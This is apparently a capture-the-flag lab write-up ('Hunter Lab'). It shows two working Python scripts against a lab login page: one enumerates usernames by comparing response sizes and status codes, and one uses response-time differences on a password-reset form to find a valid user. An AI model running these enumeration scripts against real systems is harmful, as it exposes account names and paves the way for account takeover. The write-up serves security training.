# Hunter Lab

From nmap scan results and it was given too we find the login page on port 80.

Tried bruteforcing all the usernames using burpsuite expecting any change in response size.

![burp_login](login_burp.png)

Since burp was slow, I ran a python script to do the same.

```python

import requests
import time
import secrets
import string

TARGET = "http://10.1.243.184/login"
WORDLIST = "usernames.txt"

DELAY = 0.2
TIMEOUT = 10

session = requests.Session()

def send_login(username):
    data = {
        "username": username,
        "password": "tryhacksmartme321"
    }

    return session.post(
        TARGET,
        data=data,
        timeout=TIMEOUT,
        allow_redirects=False
    )


random_user = "nonexistent_" + "".join(
    secrets.choice(string.ascii_lowercase + string.digits)
    for _ in range(16)
)

baseline = send_login(random_user)

print(f"[*] Baseline status: {baseline.status_code}")
print(f"[*] Baseline length: {len(baseline.text)}")

with open(WORDLIST, "r") as file:
    usernames = [line.strip() for line in file if line.strip()]

print(f"[*] Loaded {len(usernames)} usernames")

valid_candidates = []

for index, username in enumerate(usernames, start=1):
    try:
        response = send_login(username)

        # Compare response characteristics.
        different = (
            response.status_code != baseline.status_code
            or len(response.text) != len(baseline.text)
            or response.headers.get("Location")
            != baseline.headers.get("Location")
        )

        if different:
            print(
                f"[+] Possible username: {username} "
                f"(Status: {response.status_code}, "
                f"Length: {len(response.text)})"
            )
            valid_candidates.append(username)

        print(f"[*] Progress: {index}/{len(usernames)}", end="\r")

        time.sleep(DELAY)

    except requests.RequestException as error:
        print(f"\n[-] Error testing {username}: {error}")

print("\n\n========== RESULTS ==========")

for username in valid_candidates:
    print(username)

print(f"\n[*] Possible candidates: {len(valid_candidates)}")

```

Didnt get any successful username.

There was a forgot password option and user had to enter username to to reset the password.

Then thought that maybe there could be time difference for valid or invalid users, so ran a python script to calculate the average response time for each user and compare

```python
import requests
import time
import statistics

URL = "http://10.1.243.184/reset"
WORDLIST = "usernames.txt"
RETRIES = 5

session = requests.Session()

with open(WORDLIST) as f:
    usernames = [line.strip() for line in f if line.strip()]

print(f"[*] Testing {len(usernames)} usernames\n")

for username in usernames:
    timings = []

    for _ in range(RETRIES):
        start = time.perf_counter()

        response = session.post(
            URL,
            data={"username": username},
            timeout=10
        )

        timings.append(time.perf_counter() - start)

    avg = statistics.mean(timings)

    print(f"{username:25} Average: {avg:.4f}s")
```
This measures five requests per username and calculates the average response time.

After running this script, it was easy to figure out the user who had the higher response time.